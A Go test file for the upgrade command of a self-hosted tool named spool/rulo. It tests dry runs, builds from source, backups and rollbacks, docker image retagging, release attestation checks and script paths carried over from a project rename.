// Without root it refuses; --dry-run prints the plan and changes nothing.
func TestUpgradeNeedsRootAndADryRunChangesNothing(t *testing.T) {
	_, up, host, _ := newUpgradeEnv(t)
	up.euid = func() int { return 1000 }
	if err := up.run(context.Background()); err == nil || !strings.Contains(err.Error(), "root") || len(host.commands()) != 0 {
		t.Fatalf("as a user: %v, ran %q; want a refusal before any command", err, host.commands())
	}

	env, up, host, out := newUpgradeEnv(t)
	up.euid = func() int { return 1000 }
	up.dryRun = true
	if err := up.run(context.Background()); err != nil {
		t.Fatal(err)
	}
	if got := host.commands(); !slices.Equal(got, append(append([]string{"systemctl show"}, settleReads...), langfuseRead, volumesRead, networksRead)) {
		t.Errorf("a dry run ran %q; want only reads", got)
	}
	for _, want := range []string{env.bin, env.dataDir, "systemctl stop spool", "spool-backup.sh", "into a directory of theirs beside it"} {
		if !strings.Contains(out.String(), want) {
			t.Errorf("the plan lacks %q:\n%s", want, out)
		}
	}
	if read(t, env.bin) != "old spool" {
		t.Error("a dry run changed the binary")
	}
}

// main is built in the checkout the unit runs from, by its owner through
// a login shell, never root; when the unit runs that checkout's bin/spool
// the build is the install, and the previous pair is kept before it.
func TestUpgradeBuildsMainAsTheCheckoutOwner(t *testing.T) {
	env, up, host, out := newUpgradeEnv(t)
	checkout := filepath.Join(env.root, "opt/spool")
	write(t, filepath.Join(checkout, ".git/HEAD"), "ref: refs/heads/main\n")
	env.bin, env.hook = filepath.Join(checkout, "bin/spool"), filepath.Join(checkout, "bin/spool-hook")
	write(t, env.bin, "old spool")
	write(t, env.hook, "old hook")
	// the checkout's own scripts, which the upgrade installs (#1583)
	write(t, filepath.Join(checkout, "scripts/spool-backup.sh"), "#!/bin/sh\n# main's backup\n")
	write(t, filepath.Join(checkout, "scripts/spool-restore.sh"), "#!/bin/sh\n# main's restore\n")
	const described = "v0.5.1-160-gabc1234"
	env.candidateVersion, env.startsAs = described, described
	me, _ := user.Current()
	host.answer = func(cmd hostCmd) (string, error, bool) {
		if !cmd.Login {
			return "", nil, false
		}
		if cmd.User != me.Username {
			t.Errorf("%s ran as %q; want the checkout's owner", cmd.Name, cmd.User)
		}
		if strings.HasSuffix(cmd.Name, "make build") {
			if read(t, env.bin+".previous") != "old spool" {
				t.Error("make build ran before the previous binary was kept")
			}
			write(t, env.bin, "built spool")
			write(t, env.hook, "built hook")
		}
		if strings.HasSuffix(cmd.Name, "git describe --tags --always --dirty") {
			return described + "\n", nil, true
		}
		return "", nil, true
	}
	up.target = "main"
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	owner := me.Username + "$ "
	want := []string{
		"systemctl show",
		settleReads[0], settleReads[1],
		owner + buildTools,
		"docker image inspect --format {{.Id}} spool-workstation",
		"docker tag sha256:old-spool-workstation spool-workstation:spool-previous",
		"docker image inspect --format {{.Id}} spool-egress",
		"docker tag sha256:old-spool-egress spool-egress:spool-previous",
		owner + "git fetch --tags origin && git checkout main && git pull --ff-only origin main",
		owner + "make build",
		owner + "make image IMAGE_NAME=spool",
		owner + "git describe --tags --always --dirty",
		"nobody --version",
		"nobody migrations",
		"systemctl stop spool",
		"backup",
		"systemctl start spool",
		langfuseRead, volumesRead, networksRead,
	}
	if got := host.commands(); !slices.Equal(got, want) {
		t.Errorf("ran\n  %s\nwant\n  %s", strings.Join(got, "\n  "), strings.Join(want, "\n  "))
	}
	if read(t, env.bin) != "built spool" || read(t, env.bin+".previous") != "old spool" {
		t.Errorf("binary %q, previous %q", read(t, env.bin), read(t, env.bin+".previous"))
	}
	if want := []string{"backup: #!/bin/sh\n# main's backup\n"}; !slices.Equal(env.ranWith, want) {
		t.Errorf("the backup ran with %q; want the checkout's script", env.ranWith)
	}
	if got := read(t, env.restorePath); got != "#!/bin/sh\n# main's restore\n" {
		t.Errorf("%s holds %q; want the checkout's", env.restorePath, got)
	}
}

// A refused source build puts back the image ids make image moved.
func TestUpgradeARefusedBuildPutsTheImagesBack(t *testing.T) {
	env, up, host, _ := newUpgradeEnv(t)
	checkout := filepath.Join(env.root, "opt/spool")
	write(t, filepath.Join(checkout, ".git/HEAD"), "ref: refs/heads/main\n")
	write(t, filepath.Join(checkout, "bin/spool"), "built spool")
	write(t, filepath.Join(checkout, "bin/spool-hook"), "built hook")
	env.candidateVersion = "v0.5.1-160-gabc1234"
	names, _ := sqlite.Migrations()
	env.migrations = names[0] + "\n"
	host.answer = func(cmd hostCmd) (string, error, bool) {
		if !cmd.Login {
			return "", nil, false
		}
		if strings.HasSuffix(cmd.Name, "git describe --tags --always --dirty") {
			return env.candidateVersion + "\n", nil, true
		}
		return "", nil, true
	}
	up.target, up.fromSource = "main", checkout
	if err := up.run(context.Background()); err == nil || stopped(host) {
		t.Fatalf("upgrade = %v; want a refusal before the stop", err)
	}
	got := host.commands()
	if !slices.Equal(got[len(got)-2:], []string{"docker tag spool-workstation:spool-previous spool-workstation", "docker tag spool-egress:spool-previous spool-egress"}) {
		t.Errorf("after the refusal ran %q; want the recorded images retagged", got)
	}
}

// Before the stop, the upgrade checks it can back up: the installed
// scripts are there, and the backup directory has room.
func TestUpgradeChecksItCanBackUpBeforeTheStop(t *testing.T) {
	env, up, host, _ := newUpgradeEnv(t)
	if err := os.Remove(env.restorePath); err != nil {
		t.Fatal(err)
	}
	if err := up.run(context.Background()); err == nil || !strings.Contains(err.Error(), "isn't installed") || stopped(host) {
		t.Errorf("no restore script: %v; want a refusal before the stop", err)
	}

	_, up, host, _ = newUpgradeEnv(t)
	up.freeAt = func(string) (uint64, error) { return 1 << 20, nil }
	if err := up.run(context.Background()); err == nil || !strings.Contains(err.Error(), "MiB free") || stopped(host) {
		t.Errorf("a full disk: %v; want a refusal before the stop", err)
	}

	// spool-backup.sh refuses an --out inside the data directory; the
	// upgrade refuses it before it builds or stops anything (#1085)
	for _, under := range []string{"", "/backups", "/./"} {
		env, up, host, _ := newUpgradeEnv(t)
		dir := env.dataDir + under
		up.backupDir = dir
		err := up.run(context.Background())
		if err == nil || !strings.Contains(err.Error(), "inside the data directory") || stopped(host) {
			t.Errorf("--backup-dir %s: %v; want a refusal before the stop", dir, err)
		}
		for _, cmd := range host.commands() {
			if !strings.HasPrefix(cmd, "systemctl show") {
				t.Errorf("--backup-dir %s ran %q before refusing; want nothing but reading the unit", dir, cmd)
			}
		}
	}
}

// within compares a backup directory with the data directory as
// spool-backup.sh does: the directory itself and anything under it are
// inside, a sibling that shares a prefix is not.
func TestWithinMatchesTheBackupScriptsRule(t *testing.T) {
	for dir, want := range map[string]bool{
		"/var/lib/spool":          true,
		"/var/lib/spool/":         true,
		"/var/lib/spool/backups":  true,
		"/var/lib/spool/../spool": true,
		"/var/lib/spool-backups":  false,
		"/var/lib":                false,
		"/var/backups/spool":      false,
	} {
		if got, err := within(dir, "/var/lib/spool"); err != nil || got != want {
			t.Errorf("within(%q, /var/lib/spool) = %v, %v; want %v", dir, got, err, want)
		}
	}
}

// When the unit runs the checkout's own bin/spool, a refused build is not
// left as the binary the next restart starts: the previous one goes back.
func TestUpgradeARefusedInPlaceBuildPutsThePreviousBack(t *testing.T) {
	env, up, host, _ := newUpgradeEnv(t)
	checkout := filepath.Join(env.root, "opt/spool")
	write(t, filepath.Join(checkout, ".git/HEAD"), "ref: refs/heads/main\n")
	env.bin, env.hook = filepath.Join(checkout, "bin/spool"), filepath.Join(checkout, "bin/spool-hook")
	write(t, env.bin, "old spool")
	write(t, env.hook, "old hook")
	env.candidateVersion = "v0.5.1-160-gabc1234"
	names, _ := sqlite.Migrations()
	env.migrations = names[0] + "\n"
	host.answer = func(cmd hostCmd) (string, error, bool) {
		if !cmd.Login {
			return "", nil, false
		}
		if strings.HasSuffix(cmd.Name, "make build") {
			write(t, env.bin, "refused spool")
			write(t, env.hook, "refused hook")
		}
		if strings.HasSuffix(cmd.Name, "git describe --tags --always --dirty") {
			return env.candidateVersion + "\n", nil, true
		}
		return "", nil, true
	}
	up.target = "main"
	if err := up.run(context.Background()); err == nil || !strings.Contains(err.Error(), "refusing a downgrade") || stopped(host) {
		t.Fatalf("upgrade = %v; want a downgrade refusal before the stop", err)
	}
	if got, hook := read(t, env.bin), read(t, env.hook); got != "old spool" || hook != "old hook" {
		t.Errorf("after the refusal the unit's pair is %q, %q; want the previous build", got, hook)
	}
}

// A source build installs the bytes it checked: a bin/ the checkout's
// owner rewrites after the check changes nothing that is installed.
func TestUpgradeInstallsTheBuildItChecked(t *testing.T) {
	env, up, host, out := newUpgradeEnv(t)
	checkout := filepath.Join(env.root, "home/spool/src")
	write(t, filepath.Join(checkout, ".git/HEAD"), "ref: refs/heads/main\n")
	const described = "v0.5.1-160-gabc1234"
	env.candidateVersion, env.startsAs = described, described
	host.answer = func(cmd hostCmd) (string, error, bool) {
		if cmd.User == "nobody" && cmd.Args[0] == "--version" {
			write(t, filepath.Join(checkout, "bin/spool"), "swapped spool")
			return "", nil, false
		}
		if !cmd.Login {
			return "", nil, false
		}
		if strings.HasSuffix(cmd.Name, "make build") {
			write(t, filepath.Join(checkout, "bin/spool"), "built spool")
			write(t, filepath.Join(checkout, "bin/spool-hook"), "built hook")
		}
		if strings.HasSuffix(cmd.Name, "git describe --tags --always --dirty") {
			return described + "\n", nil, true
		}
		return "", nil, true
	}
	up.target, up.fromSource = "main", checkout
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	if got := read(t, env.bin); got != "built spool" {
		t.Errorf("installed %q; want the build that was checked", got)
	}
}

// The upgrade backs up the data directory alone, since it changes no
// workstation volume, and says each step as it starts, with the time
// since it began, so the stretch with the hub down never reads as a hang
// (#947).
func TestUpgradeBacksUpTheDataAloneAndSaysEachStep(t *testing.T) {
	env, up, host, out := newUpgradeEnv(t)
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	var backup *hostCmd
	for i, cmd := range host.ran {
		if cmd.Name == env.backupPath {
			backup = &host.ran[i]
		}
	}
	if backup == nil || !slices.Contains(backup.Args, "--no-volumes") || slices.Contains(backup.Args, "--image") {
		t.Errorf("the backup ran as %v; want --no-volumes and no image", backup)
	}
	last := -1
	for _, want := range []string{"]: pulling ", "]: stopping spool", "]: backing up " + env.dataDir, "]: backup ",
		"]: starting spool", "]: waiting up to ", "answers healthy"} {
		at := strings.Index(out.String(), want)
		if at <= last {
			t.Fatalf("%q is missing or out of order:\n%s", want, out)
		}
		last = at
	}
	if !strings.Contains(out.String(), "rulo upgrade [0s]: ") {
		t.Errorf("the steps carry no elapsed time:\n%s", out)
	}
}

// A source build whose tools the owner's login shell doesn't find is
// refused before anything moves, dry run or not, naming each tool and
// where its PATH belongs (#945). Every owner script loads the version
// managers' Node first.
func TestUpgradeRefusesASourceBuildMissingItsTools(t *testing.T) {
	for _, dryRun := range []bool{true, false} {
		env, up, host, out := newUpgradeEnv(t)
		checkout := filepath.Join(env.root, "src/spool")
		write(t, filepath.Join(checkout, ".git/HEAD"), "ref: refs/heads/main\n")
		host.answer = func(cmd hostCmd) (string, error, bool) {
			if !cmd.Login {
				return "", nil, false
			}
			if !strings.HasPrefix(cmd.Name, buildPath) {
				t.Errorf("%s runs without the version managers' PATH", cmd)
			}
			return "missing node\nmissing npm\nno docker\n", nil, true
		}
		up.target, up.fromSource, up.dryRun = "main", checkout, dryRun
		err := up.run(context.Background())
		if err == nil || !strings.Contains(err.Error(), "finds no node, npm") ||
			!strings.Contains(err.Error(), "~/.profile") || !strings.Contains(err.Error(), "usermod -aG docker") {
			t.Fatalf("dry run %v: %v; want node, npm and docker named", dryRun, err)
		}
		me, _ := user.Current()
		if got := host.commands(); !slices.Equal(got, []string{"systemctl show", settleReads[0], settleReads[1], me.Username + "$ " + buildTools}) {
			t.Errorf("dry run %v ran %q; want only the unit and image reads and the tool check", dryRun, got)
		}
		if strings.Contains(out.String(), "plan for unit") {
			t.Errorf("dry run %v printed a plan it can't carry out:\n%s", dryRun, out)
		}
	}
}

// The rollback's images are kept under the repository's spool-previous
// tag, whatever the unit names them with.
func TestPreviousImageKeepsTheRepository(t *testing.T) {
	for image, want := range map[string]string{
		"spool-workstation":                          "spool-workstation:spool-previous",
		"spool-egress:latest":                        "spool-egress:spool-previous",
		"registry.local:5000/spool-workstation":      "registry.local:5000/spool-workstation:spool-previous",
		"registry.local:5000/spool-egress:v1":        "registry.local:5000/spool-egress:spool-previous",
		"ghcr.io/enes-alatas/spool-egress@sha256:ab": "ghcr.io/enes-alatas/spool-egress:spool-previous",
	} {
		if got := previousImage(image); got != want {
			t.Errorf("previousImage(%q) = %q; want %q", image, got, want)
		}
	}
}

// An image that can't be kept for a rollback refuses the upgrade before
// anything is built, pulled or stopped.
func TestUpgradeRefusesWhenItCantKeepThePreviousImages(t *testing.T) {
	_, up, host, _ := newUpgradeEnv(t)
	host.answer = func(cmd hostCmd) (string, error, bool) {
		if cmd.Name == "docker" && cmd.Args[0] == "tag" && cmd.Args[2] == "spool-egress:spool-previous" {
			return "", errors.New("no space left on device"), true
		}
		return "", nil, false
	}
	err := up.run(context.Background())
	if err == nil || !strings.Contains(err.Error(), "nothing changed") || stopped(host) {
		t.Fatalf("upgrade = %v; want a refusal before the stop", err)
	}
	if got := host.commands(); slices.ContainsFunc(got, func(command string) bool { return strings.HasPrefix(command, "docker pull") }) {
		t.Errorf("ran %q; want nothing pulled", got)
	}
}

// scriptsArchive is a release that carries its backup and restore
// scripts under scripts/, as release-build.sh packs them (#1583).
func scriptsArchive(t *testing.T) []byte {
	name := "spool_" + testTag + "_" + goPlatform()
	return releaseArchive(t, []tar.Header{
		{Name: name + "/", Typeflag: tar.TypeDir},
		{Name: name + "/spool", Typeflag: tar.TypeReg},
		{Name: name + "/spool-hook", Typeflag: tar.TypeReg},
		{Name: name + "/scripts/", Typeflag: tar.TypeDir},
		{Name: name + "/scripts/spool-backup.sh", Typeflag: tar.TypeReg},
		{Name: name + "/scripts/spool-restore.sh", Typeflag: tar.TypeReg},
	}, map[string]string{
		name + "/spool": "new spool", name + "/spool-hook": "new hook",
		name + "/scripts/spool-backup.sh": "#!/bin/sh\n# new backup\n", name + "/scripts/spool-restore.sh": "#!/bin/sh\n# new restore\n",
	})
}

// A release that carries its scripts installs them before the backup,
// which runs the new one, and keeps those it replaced (#1583).
func TestUpgradeInstallsTheTargetsScriptsBeforeTheBackup(t *testing.T) {
	env, up, _, out := newUpgradeEnv(t)
	env.setArchive(scriptsArchive(t))
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	for path, want := range map[string]string{
		env.backupPath: "#!/bin/sh\n# new backup\n", env.restorePath: "#!/bin/sh\n# new restore\n",
		env.backupPath + ".previous": "#!/bin/sh\n", env.restorePath + ".previous": "#!/bin/sh\n",
	} {
		if got := read(t, path); got != want {
			t.Errorf("%s holds %q; want %q", path, got, want)
		}
	}
	for _, path := range []string{env.backupPath, env.restorePath} {
		if info, err := os.Stat(path); err != nil || info.Mode().Perm() != 0o755 {
			t.Errorf("%s is %v, %v; want mode 0755", path, info, err)
		}
	}
	if want := []string{"backup: #!/bin/sh\n# new backup\n"}; !slices.Equal(env.ranWith, want) {
		t.Errorf("the backup ran with %q; want the target's script", env.ranWith)
	}
	if !strings.Contains(out.String(), "installing the target's scripts as "+env.backupPath) {
		t.Errorf("the output doesn't say it installed the scripts:\n%s", out)
	}

	// a hub that never had them gets them, instead of a refusal
	env, up, _, out = newUpgradeEnv(t)
	env.setArchive(scriptsArchive(t))
	for _, path := range []string{env.backupPath, env.restorePath} {
		if err := os.Remove(path); err != nil {
			t.Fatal(err)
		}
	}
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade with no scripts installed: %v\n%s", err, out)
	}
	if got := read(t, env.backupPath); got != "#!/bin/sh\n# new backup\n" {
		t.Errorf("%s holds %q; want the target's", env.backupPath, got)
	}
	if _, err := os.Stat(env.backupPath + ".previous"); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("a hub with no script kept a previous one: %v", err)
	}
}

// A rollback restores with the target's restore script, which wrote
// nothing the previous one can't read, then puts the previous scripts back
// with the previous build; a failed backup puts them back too (#1583).
func TestUpgradeARollbackPutsThePreviousScriptsBack(t *testing.T) {
	env, up, host, out := newUpgradeEnv(t)
	env.setArchive(scriptsArchive(t))
	env.startsAs = "v0.5.1"
	err := up.run(context.Background())
	if err == nil || !strings.Contains(err.Error(), "rolled back") {
		t.Fatalf("upgrade = %v; want a rollback\n%s", err, out)
	}
	if want := []string{"backup: #!/bin/sh\n# new backup\n", "restore: #!/bin/sh\n# new restore\n"}; !slices.Equal(env.ranWith, want) {
		t.Errorf("the scripts ran as %q; want the target's backup, then its restore", env.ranWith)
	}
	for _, path := range []string{env.backupPath, env.restorePath} {
		if got := read(t, path); got != "#!/bin/sh\n" {
			t.Errorf("%s holds %q after the rollback; want the previous one", path, got)
		}
	}
	if got := host.commands(); got[len(got)-1] != "systemctl start spool" {
		t.Errorf("the rollback ended with %q; want the previous build started", got[len(got)-1])
	}

	env, up, host, _ = newUpgradeEnv(t)
	env.setArchive(scriptsArchive(t))
	host.answer = func(cmd hostCmd) (string, error, bool) {
		if cmd.Name == env.backupPath {
			return "", errors.New("spool-backup: spool.db is open"), true
		}
		return "", nil, false
	}
	if err := up.run(context.Background()); err == nil || !strings.Contains(err.Error(), "backup failed") {
		t.Fatalf("upgrade = %v; want the backup's failure", err)
	}
	if got := read(t, env.backupPath); got != "#!/bin/sh\n" {
		t.Errorf("after a failed backup %s holds %q; want the previous one", env.backupPath, got)
	}
}

// A target that carries no scripts leaves those installed alone, and
// still needs them there; the hub's own user, upgrading a hub with no
// unit, can't write them, so it never installs any (#1583).
func TestUpgradeATargetWithoutScriptsUsesThoseInstalled(t *testing.T) {
	env, up, _, out := newUpgradeEnv(t)
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	if got := read(t, env.backupPath); got != "#!/bin/sh\n" {
		t.Errorf("%s holds %q; want the installed one untouched", env.backupPath, got)
	}
	if _, err := os.Stat(env.backupPath + ".previous"); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("a target with no scripts kept a previous one: %v", err)
	}

	_, up, _, _ = newUpgradeEnv(t)
	up.noUnit = true
	up.euid = func() int { return 1000 }
	if got := up.scripts(candidate{backup: "b", restore: "r"}); got != nil {
		t.Errorf("as the hub's own user the upgrade would install %q; want none", got)
	}
}

// argAfter is the value that follows flag in args, "" when none does.
func argAfter(args []string, flag string) string {
	for i, arg := range args {
		if arg == flag && i+1 < len(args) {
			return args[i+1]
		}
	}
	return ""
}

// handedOver names each file in a directory the upgrade handed over to
// the hub's user as <handed over>/<name>, as the order tests read it.
func handedOver(args []string) []string {
	out := slices.Clone(args)
	for i, arg := range out {
		if strings.HasPrefix(filepath.Base(filepath.Dir(arg)), ".rulo-upgrade-") {
			out[i] = "<handed over>/" + filepath.Base(arg)
		}
	}
	return out
}

// A release from the rename on carries a rulo archive, which the upgrade
// takes first: its rulo and rulo-hook are checked under their own name and
// installed over whatever the unit names, so a hub installed as spool keeps
// its paths (ADR-0074). A release with only the spool archive,
// from before the rename, is the fallback the other tests take.
func TestUpgradeTakesTheRuloArchiveFirst(t *testing.T) {
	env, up, host, out := newUpgradeEnv(t)
	name := "rulo_" + testTag + "_" + goPlatform()
	env.archiveName = name
	env.setArchive(releaseArchive(t, []tar.Header{
		{Name: name + "/", Typeflag: tar.TypeDir},
		{Name: name + "/rulo", Typeflag: tar.TypeReg},
		{Name: name + "/rulo-hook", Typeflag: tar.TypeReg},
		{Name: name + "/rulo-github", Typeflag: tar.TypeReg},
	}, map[string]string{name + "/rulo": "new rulo", name + "/rulo-hook": "new rulo hook", name + "/rulo-github": "new rulo github"}))
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	if got := host.commands(); !slices.Equal(got, releaseOrder) {
		t.Errorf("ran\n  %s\nwant\n  %s", strings.Join(got, "\n  "), strings.Join(releaseOrder, "\n  "))
	}
	for path, want := range map[string]string{
		env.bin: "new rulo", env.hook: "new rulo hook", filepath.Join(env.binDir, "spool-github"): "new rulo github",
	} {
		if got := read(t, path); got != want {
			t.Errorf("%s holds %q; want %q", path, got, want)
		}
	}
	for _, stray := range []string{"rulo", "rulo-hook", "rulo-github"} {
		if _, err := os.Stat(filepath.Join(env.binDir, stray)); !errors.Is(err, os.ErrNotExist) {
			t.Errorf("the upgrade put a %s beside the unit's spool: %v", stray, err)
		}
	}
}

// A release signed before the repository rename names enes-alatas/spool,
// and one after names enes-alatas/rulo: either verifies, and no other
// repository's does (ADR-0074).
func TestUpgradeAcceptsAnAttestationUnderEitherRepositoryName(t *testing.T) {
	me, _ := user.Current()
	for signedAs, verifies := range map[string]bool{"enes-alatas/spool": true, "enes-alatas/rulo": true, "someone/rulo": false} {
		_, up, host, out := newUpgradeEnv(t)
		up.lookGh = func() (string, error) { return "/usr/bin/gh", nil }
		up.getenv = func(key string) string { return map[string]string{"SUDO_USER": me.Username}[key] }
		var asked []string
		host.answer = func(cmd hostCmd) (string, error, bool) {
			if cmd.Name != "/usr/bin/gh" {
				return "", nil, false
			}
			if slices.Equal(cmd.Args[:2], []string{"attestation", "verify"}) {
				repo := argAfter(cmd.Args, "--repo")
				asked = append(asked, repo)
				if repo != signedAs {
					return "", errors.New("verification failed"), true
				}
			}
			return "", nil, true
		}
		err := up.run(context.Background())
		switch {
		case verifies && (err != nil || !strings.Contains(out.String(), "attestation verifies")):
			t.Errorf("signed as %s: %v\n%s", signedAs, err, out)
		case !verifies && (err == nil || stopped(host)):
			t.Errorf("signed as %s: %v; want a refusal before the stop", signedAs, err)
		}
		if !verifies && !slices.Equal(asked, attestedRepos) {
			t.Errorf("signed as %s: asked %v; want each of %v", signedAs, asked, attestedRepos)
		}
	}
}

// v09Host makes env a hub a v0.9 upgrade brought here: its scripts only at
// their paths from before the rename (ADR-0074).
func v09Host(t *testing.T, env *upgradeEnv) {
	t.Helper()
	for _, path := range []string{env.backupPath, env.restorePath} {
		if err := os.Remove(path); err != nil {
			t.Fatal(err)
		}
	}
	write(t, env.legacyBackup, "#!/bin/sh\n# v0.9 backup\n")
	write(t, env.legacyRestore, "#!/bin/sh\n# v0.9 restore\n")
}

// On a hub whose scripts are at their old paths, the upgrade installs the
// target's at the new ones and leaves the old ones as links to them, so an
// operator's timer still backs up; a rollback puts the old files back
// (ADR-0074).
func TestUpgradeLeavesTheOldScriptPathsAsLinks(t *testing.T) {
	env, up, _, out := newUpgradeEnv(t)
	v09Host(t, env)
	env.setArchive(scriptsArchive(t))
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	for old, target := range map[string]string{env.legacyBackup: env.backupPath, env.legacyRestore: env.restorePath} {
		if to, err := os.Readlink(old); err != nil || to != target {
			t.Errorf("%s links to %q, %v; want %s", old, to, err, target)
		}
	}
	if got := read(t, env.legacyBackup); got != "#!/bin/sh\n# new backup\n" {
		t.Errorf("%s reads %q; want the target's script through the link", env.legacyBackup, got)
	}
	if got := read(t, env.legacyBackup+".previous"); got != "#!/bin/sh\n# v0.9 backup\n" {
		t.Errorf("%s.previous holds %q; want the old script", env.legacyBackup, got)
	}
	if want := []string{"backup: #!/bin/sh\n# new backup\n"}; !slices.Equal(env.ranWith, want) {
		t.Errorf("the backup ran with %q; want the target's script", env.ranWith)
	}
	if !strings.Contains(out.String(), "rulo-data-20261016T000000Z.tar.gz") {
		t.Errorf("the output doesn't name the rulo-data backup the new path writes:\n%s", out)
	}

	// a second upgrade finds the links in place and leaves them be
	env.setArchive(scriptsArchive(t))
	up.scriptsKept = nil
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("second upgrade: %v\n%s", err, out)
	}
	if slices.Contains(up.scriptsKept, env.legacyBackup) {
		t.Errorf("the second upgrade kept %s, already a link, as a previous script", env.legacyBackup)
	}

	env, up, _, out = newUpgradeEnv(t)
	v09Host(t, env)
	env.setArchive(scriptsArchive(t))
	env.startsAs = "v0.5.1"
	if err := up.run(context.Background()); err == nil || !strings.Contains(err.Error(), "rolled back") {
		t.Fatalf("upgrade = %v; want a rollback\n%s", err, out)
	}
	for path, want := range map[string]string{env.legacyBackup: "#!/bin/sh\n# v0.9 backup\n", env.legacyRestore: "#!/bin/sh\n# v0.9 restore\n"} {
		if info, err := os.Lstat(path); err != nil || !info.Mode().IsRegular() {
			t.Errorf("after the rollback %s is %v, %v; want a file again", path, info, err)
		}
		if got := read(t, path); got != want {
			t.Errorf("after the rollback %s holds %q; want %q", path, got, want)
		}
	}
}

// A target that carries no scripts backs up through those a v0.9 upgrade
// installed at the old paths, when the new ones aren't there (ADR-0074).
func TestUpgradeATargetWithoutScriptsUsesTheOldPaths(t *testing.T) {
	env, up, _, out := newUpgradeEnv(t)
	v09Host(t, env)
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	if want := []string{"backup: #!/bin/sh\n# v0.9 backup\n"}; !slices.Equal(env.ranWith, want) {
		t.Errorf("the backup ran with %q; want the one installed at the old path", env.ranWith)
	}
	if _, err := os.Lstat(env.backupPath); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("a target with no scripts put one at %s: %v", env.backupPath, err)
	}
}

// A unit's backups go where they went before the rename while only that
// directory is there, so retention sees one history (ADR-0074).
func TestUpgradeKeepsTheBackupDirFromBeforeTheRename(t *testing.T) {
	env, up, _, out := newUpgradeEnv(t)
	if err := os.MkdirAll(env.legacyBackupDir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	if up.backupDir != env.legacyBackupDir {
		t.Errorf("the backup went to %s; want %s, the one there", up.backupDir, env.legacyBackupDir)
	}

	env, up, _, out = newUpgradeEnv(t)
	for _, dir := range []string{env.legacyBackupDir, env.backupDir} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	if err := up.run(context.Background()); err != nil {
		t.Fatalf("upgrade: %v\n%s", err, out)
	}
	if up.backupDir != env.backupDir {
		t.Errorf("with both there the backup went to %s; want %s", up.backupDir, env.backupDir)
	}
}

// The backup's files are read under either name (ADR-0074, for good).
func TestBackupFilesReadsEitherName(t *testing.T) {
	for _, prefix := range []string{"rulo", "spool"} {
		said := "volume rulo-ws-1 (loop elliot)\n/b/" + prefix + "-data-1.tar.gz\n/b/" + prefix + "-keys-1.tar   <- store apart from the data file\n"
		if data, keys := backupFiles(said); data != "/b/"+prefix+"-data-1.tar.gz" || keys != "/b/"+prefix+"-keys-1.tar" {
			t.Errorf("%s: backupFiles = %q, %q", prefix, data, keys)
		}
	}
}
